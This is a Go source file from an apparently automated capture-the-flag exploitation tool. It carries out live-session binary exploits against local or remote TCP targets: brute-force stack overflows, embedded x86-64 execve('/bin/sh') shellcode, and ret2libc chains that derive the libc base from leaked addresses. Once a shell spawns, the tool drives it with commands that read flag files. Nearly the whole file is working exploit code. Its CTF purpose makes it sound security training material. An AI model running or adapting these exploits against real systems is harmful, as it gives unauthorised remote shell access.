package solve

import (
	"bytes"
	"context"
	"debug/elf"
	"fmt"
	"os"
	"os/exec"
	"regexp"
	"strconv"
	"time"

	"github.com/MoriartyPuth/PwnProbes/internal/execution"
	"github.com/MoriartyPuth/PwnProbes/internal/runner"
)

// These strategies use a runtime address the target leaks at run time. They run
// over a live session (local subprocess or remote TCP), reading the leak and
// sending the exploit within one connection, so they work with ASLR enabled and
// against a remote service. After control transfer a shell is spawned and driven
// with a trailing `cat flag.txt` so the flag reaches the transcript.

// driveShell is sent to the spawned shell after the overflow line. The labs make
// stdin unbuffered, so the vulnerable read consumes only its line and leaves this
// for the shell. It tries the common flag locations so the same command works for
// a local lab (flag.txt beside the binary) and a remote challenge (flag in the
// working directory or the user's home).
const driveShell = "cat flag flag.txt ./flag ./flag.txt /flag /flag.txt 2>/dev/null; cat /home/*/flag 2>/dev/null\n"

// execveBinSh is a null-tolerant, newline-free x86-64 execve("/bin/sh",
// ["/bin/sh"], NULL). gets() stops only at a newline, so embedded NUL bytes are
// fine; argv[0] is set so the spawned shell reads commands from stdin.
var execveBinSh = []byte{
	0x48, 0x31, 0xd2, 0x48, 0xbb, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
	0x52, 0x53, 0x48, 0x89, 0xe7, 0x52, 0x57, 0x48, 0x89, 0xe6, 0x6a, 0x3b, 0x58, 0x0f, 0x05,
}

var leakRe = regexp.MustCompile(`0x[0-9a-fA-F]{6,}`)

// leakOffsets lists overflow lengths to try when a leak is known; it covers the
// return-address offsets of small and large buffers alike.
func leakOffsets() []int {
	out := []int{}
	for v := 8; v <= 320; v += 8 {
		out = append(out, v)
	}
	return out
}

// parseLeaks returns the distinct pointer-sized values printed in out.
func parseLeaks(out string) []uint64 {
	var leaks []uint64
	seen := map[uint64]bool{}
	for _, m := range leakRe.FindAllString(out, -1) {
		v, err := strconv.ParseUint(m[2:], 16, 64)
		if err != nil || v < 0x1000 || seen[v] {
			continue
		}
		seen[v] = true
		leaks = append(leaks, v)
	}
	return leaks
}

func (s *solver) idle() time.Duration {
	if s.remote != "" {
		return 600 * time.Millisecond
	}
	return 300 * time.Millisecond
}

// open starts a connection to the target: a remote TCP service when a remote
// address is set, otherwise a local subprocess running in the binary's directory.
func (s *solver) open(ctx context.Context) (execution.Session, func(), error) {
	if s.remote != "" {
		conn, err := s.exec.Open(ctx, execution.SessionRequest{Remote: s.remote, DialTimeout: 5 * time.Second})
		return conn, func() {}, err
	}
	tmp, err := os.MkdirTemp("", "pwnprobe-sess-")
	if err != nil {
		return nil, nil, err
	}
	cleanup := func() { os.RemoveAll(tmp) }
	env := []string{"PATH=/usr/bin:/bin", "LANG=C", "LC_ALL=C", "HOME=" + tmp, "TMPDIR=" + tmp}
	conn, err := s.exec.Open(ctx, execution.SessionRequest{Program: s.path, Env: env, WorkDir: s.workDir})
	if err != nil {
		cleanup()
		return nil, nil, err
	}
	return conn, cleanup, nil
}

// liveAttempt runs one exploit attempt over a fresh connection: it reads the
// pre-input output (including any leak), lets build construct a payload from the
// leaked values, sends it followed by the shell driver, and records whether a
// non-echoed flag came back. build returns ok=false to skip (for example when the
// expected leak is absent), which is not an error.
func (s *solver) liveAttempt(ctx context.Context, strategy string, build func(leaks []uint64) (payload []byte, note string, ok bool)) (bool, error) {
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	defer cleanup()
	defer conn.Close()

	pre := conn.RecvUntilIdle(s.idle())
	leaks := parseLeaks(string(pre))
	// Record observed pointer values in the shared Knowledge so later strategies
	// can reuse them. This is a pure recording step and does not affect the
	// payload this attempt builds.
	if s.tc != nil {
		s.tc.recordLeaks(leaks)
	}
	payload, note, ok := build(leaks)
	if !ok {
		return false, nil
	}
	// Send the exploit line first and let any spawned shell come up, then send
	// the flag command as a separate write. Appending it to the same line would
	// be swallowed by the target's own stdin buffering (read-ahead) before the
	// shell inherits the descriptor; a later write reaches the shell's raw reads.
	line := append(append([]byte{}, payload...), '\n')
	if err := conn.Send(line); err != nil {
		return false, nil // target closed; a failed attempt, not a solve error
	}
	mid := conn.RecvUntilIdle(s.idle())
	_ = conn.Send([]byte(driveShell))
	post := conn.RecvUntilIdle(s.idle())
	out := string(pre) + string(mid) + string(post)

	input := append(line, []byte(driveShell)...)
	cands := s.ex.Find(out, input, "session")
	return s.finalize(strategy, note, input, runner.Result{Outcome: "session", ExitCode: -1, Stdout: out}, cands), nil
}

// maxSessionOverwrite bounds the session-based overflow search, where each
// attempt is a full connection and is therefore far more costly than a one-shot
// run.
const maxSessionOverwrite = 700

// stackOverwriteSessionStrategy is the overflow search over a live session: it
// solves a target whose win is a spawned shell (for example system("/bin/sh")
// after a guard variable is overwritten), which one-shot execution cannot drive.
// The magic-constant candidates are tried before the return-address ones, so a
// variable-overwrite target is reached quickly, and the spawned shell is driven
// by liveAttempt's trailing command. It also solves flag-printing wins, since the
// printed flag is extracted the same way.
func (s *solver) stackOverwriteSessionStrategy(ctx context.Context) (bool, error) {
	funcTails, magicTails, err := overwriteTails(s.path, s.report.Binary)
	if err != nil {
		return false, err
	}
	if len(funcTails)+len(magicTails) == 0 {
		return false, nil
	}
	attempts := 0
	for _, phase := range [][]tail{magicTails, funcTails} {
		for _, pad := range paddingLengths() {
			for _, t := range phase {
				if err := ctx.Err(); err != nil {
					return false, err
				}
				if attempts >= maxSessionOverwrite {
					s.report.Limitations = append(s.report.Limitations, fmt.Sprintf("session overflow search stopped at the %d-attempt cap", maxSessionOverwrite))
					return false, nil
				}
				attempts++
				tb := t
				done, err := s.liveAttempt(ctx, "stack_overwrite", func(leaks []uint64) ([]byte, string, bool) {
					payload := make([]byte, 0, pad+len(tb.bytes))
					for i := 0; i < pad; i++ {
						payload = append(payload, 'A')
					}
					payload = append(payload, tb.bytes...)
					if bytes.IndexByte(payload, '\n') >= 0 {
						return nil, "", false
					}
					return payload, fmt.Sprintf("padding=%d tail=%s", pad, tb.note), true
				})
				if err != nil || done {
					return done, err
				}
			}
		}
	}
	return false, nil
}

// pickStackLeak returns the leaked value most likely to be a stack address.
func pickStackLeak(leaks []uint64) (uint64, bool) {
	best, ok := uint64(0), false
	for _, l := range leaks {
		if l >= 0x7f0000000000 && l > best {
			best, ok = l, true
		}
	}
	if ok {
		return best, true
	}
	for _, l := range leaks { // fall back to the largest leak
		if l > best {
			best, ok = l, true
		}
	}
	return best, ok
}

// shellcodePayload lays shellcode after the return-address slot at off, with the
// slot pointing at it. The shellcode runs a push-based execve stub, and push
// writes below rsp; placing it at the buffer start would let it overwrite the
// instructions it is still executing, so it goes past the return slot instead.
func shellcodePayload(buf uint64, off int) ([]byte, bool) {
	payload := make([]byte, 0, off+8+len(execveBinSh))
	for len(payload) < off {
		payload = append(payload, 'A')
	}
	payload = append(payload, qword(buf+uint64(off+8))...)
	payload = append(payload, execveBinSh...)
	if bytes.IndexByte(payload, '\n') >= 0 {
		return nil, false
	}
	return payload, true
}

// shellcodeStrategy solves an executable-stack overflow that leaks its buffer
// address: it pads to the return address, points it at shellcode placed after
// the slot, and the shellcode runs.
func (s *solver) shellcodeStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["nx"].Status != "disabled" {
		return false, nil // executable stack only
	}
	for _, off := range leakOffsets() {
		if err := ctx.Err(); err != nil {
			return false, err
		}
		done, err := s.liveAttempt(ctx, "shellcode", func(leaks []uint64) ([]byte, string, bool) {
			buf, ok := pickStackLeak(leaks)
			if !ok {
				return nil, "", false
			}
			payload, ok := shellcodePayload(buf, off)
			if !ok {
				return nil, "", false
			}
			return payload, fmt.Sprintf("shellcode@%#x padding=%d", buf+uint64(off+8), off), true
		})
		if err != nil || done {
			return done, err
		}
	}
	return false, nil
}

// ret2libcStrategy solves an NX target that leaks a libc address: it resolves the
// libc base from the leak, finds system() and a "/bin/sh" string, and builds a
// pop rdi; "/bin/sh"; [ret]; system() chain to spawn a shell.
func (s *solver) ret2libcStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["pie"].Status == "enabled" || bin.Protections["nx"].Status != "enabled" {
		return false, nil
	}
	f, err := elf.Open(s.path)
	if err != nil {
		return false, err
	}
	popRDI, okRDI := findGadget(f, []byte{0x5f, 0xc3})
	ret, haveRet := retGadget(f)
	f.Close()
	if !okRDI {
		return false, nil
	}
	sysOff, binshOff, ok := s.resolveLibcCached()
	if !ok {
		s.report.Limitations = append(s.report.Limitations, "could not resolve libc system()/\"/bin/sh\"; ret2libc strategy skipped (for a remote target with a different libc, pass --libc)")
		return false, nil
	}
	// Fingerprint the base against every exported libc symbol rather than
	// assuming the leak is system(), so a puts/printf/… leak resolves too.
	syms := s.libcSymbols()
	for _, off := range leakOffsets() {
		for _, align := range []bool{true, false} {
			if align && !haveRet {
				continue
			}
			if err := ctx.Err(); err != nil {
				return false, err
			}
			done, err := s.liveAttempt(ctx, "ret2libc", func(leaks []uint64) ([]byte, string, bool) {
				base, found := resolveBaseFromLeaks(leaks, syms)
				if !found {
					return nil, "", false
				}
				system := base + sysOff
				binsh := base + binshOff
				payload := bytes.Repeat([]byte("A"), off)
				payload = append(payload, qword(popRDI)...)
				payload = append(payload, qword(binsh)...)
				if align {
					payload = append(payload, qword(ret)...)
				}
				payload = append(payload, qword(system)...)
				if bytes.IndexByte(payload, '\n') >= 0 {
					return nil, "", false
				}
				return payload, fmt.Sprintf("ret2libc padding=%d binsh=%#x system=%#x align=%v", off, binsh, system, align), true
			})
			if err != nil || done {
				return done, err
			}
		}
	}
	// Reached only when no base/chain worked. The usual cause is a target libc
	// that differs from the one offsets were resolved against.
	s.report.Limitations = append(s.report.Limitations, "ret2libc did not solve: leaked addresses did not resolve against the local libc's symbols; if the target libc differs, pass --libc with the matching libc")
	return false, nil
}

// resolveLibcCached resolves the libc system()/"/bin/sh" offsets once per run and
// reuses the result, recording it in the shared Knowledge with provenance. The
// resolution is identical to calling resolveLibc directly (same inputs, same
// result), so behavior is preserved; the win is that the fact is now shared and
// traceable instead of recomputed and discarded. With no shared context (direct
// unit-test solvers) it falls back to a plain resolve.
func (s *solver) resolveLibcCached() (sysOff, binshOff uint64, ok bool) {
	if s.tc == nil {
		return resolveLibc(s.path, s.libc)
	}
	if k := s.tc.Knowledge.Libc; k != nil {
		return k.SystemOffset, k.BinshOffset, k.Resolved
	}
	sysOff, binshOff, ok = resolveLibc(s.path, s.libc)
	source := "ldd"
	if s.libc != "" {
		source = "flag:--libc"
	}
	s.tc.Knowledge.Libc = &LibraryInfo{
		Path:         s.libc, // empty means "the binary's own libc, via ldd"
		Source:       source,
		SystemOffset: sysOff,
		BinshOffset:  binshOff,
		Resolved:     ok,
	}
	return sysOff, binshOff, ok
}

// libcPath resolves the libc to analyze: an explicit --libc when given, else the
// libc the local binary links, found with ldd.
func libcPath(binPath, libcFlag string) (string, bool) {
	if libcFlag != "" {
		return libcFlag, true
	}
	out, err := exec.Command("ldd", binPath).Output()
	if err != nil {
		return "", false
	}
	m := regexp.MustCompile(`(/[^\s]*libc[^\s]*\.so[^\s]*)`).FindSubmatch(out)
	if m == nil {
		return "", false
	}
	return string(m[1]), true
}

// libcSymbolOffsets maps exported libc function names to their file offsets, used
// to fingerprint which symbol a leaked address corresponds to.
func libcSymbolOffsets(path string) map[string]uint64 {
	lf, err := elf.Open(path)
	if err != nil {
		return nil
	}
	defer lf.Close()
	syms, err := lf.DynamicSymbols()
	if err != nil {
		return nil
	}
	out := map[string]uint64{}
	for _, sy := range syms {
		if elf.ST_TYPE(sy.Info) == elf.STT_FUNC && sy.Value != 0 {
			out[sy.Name] = sy.Value
		}
	}
	return out
}

// libcSymbols returns the exported function offsets of the target's libc.
func (s *solver) libcSymbols() map[string]uint64 {
	p, ok := libcPath(s.path, s.libc)
	if !ok {
		return nil
	}
	return libcSymbolOffsets(p)
}

// resolveBaseFromLeaks fingerprints the libc base from leaked addresses without
// assuming which symbol leaked. A loaded address shares its low 12 bits (the page
// offset) with its symbol's file offset, so for each leak it finds every exported
// symbol whose offset matches those bits and proposes base = leak - offset. The
// true base is the one the most distinct leaks agree on (random coincidences
// rarely line up across leaks); ties prefer the smallest base for determinism.
func resolveBaseFromLeaks(leaks []uint64, syms map[string]uint64) (uint64, bool) {
	support := map[uint64]map[uint64]bool{} // base -> set of leaks supporting it
	for _, l := range leaks {
		for _, off := range syms {
			if l > off && (l-off)&0xfff == 0 {
				if support[l-off] == nil {
					support[l-off] = map[uint64]bool{}
				}
				support[l-off][l] = true
			}
		}
	}
	best, bestN, ok := uint64(0), 0, false
	for base, set := range support {
		n := len(set)
		if n > bestN || (n == bestN && ok && base < best) || (n > 0 && !ok) {
			best, bestN, ok = base, n, true
		}
	}
	return best, ok
}

// resolveLibc returns the file offset of system() and of a "/bin/sh" string in
// the target's libc. When libcPath is set it is used directly (for a remote
// target whose libc differs from this machine's); otherwise the libc the local
// binary links is found with ldd.
func resolveLibc(path, libcPath string) (sysOff, binshOff uint64, ok bool) {
	if libcPath == "" {
		out, err := exec.Command("ldd", path).Output()
		if err != nil {
			return 0, 0, false
		}
		m := regexp.MustCompile(`(/[^\s]*libc[^\s]*\.so[^\s]*)`).FindSubmatch(out)
		if m == nil {
			return 0, 0, false
		}
		libcPath = string(m[1])
	}
	lf, err := elf.Open(libcPath)
	if err != nil {
		return 0, 0, false
	}
	defer lf.Close()
	syms, err := lf.DynamicSymbols()
	if err != nil {
		return 0, 0, false
	}
	for _, sy := range syms {
		if sy.Name == "system" && sy.Value != 0 {
			sysOff = sy.Value
			break
		}
	}
	if sysOff == 0 {
		return 0, 0, false
	}
	for _, sec := range lf.Sections {
		if sec.Type != elf.SHT_PROGBITS {
			continue
		}
		d, err := sec.Data()
		if err != nil {
			continue
		}
		if i := bytes.Index(d, []byte("/bin/sh\x00")); i >= 0 {
			binshOff = sec.Addr + uint64(i)
			break
		}
	}
	if binshOff == 0 {
		return 0, 0, false
	}
	return sysOff, binshOff, true
}
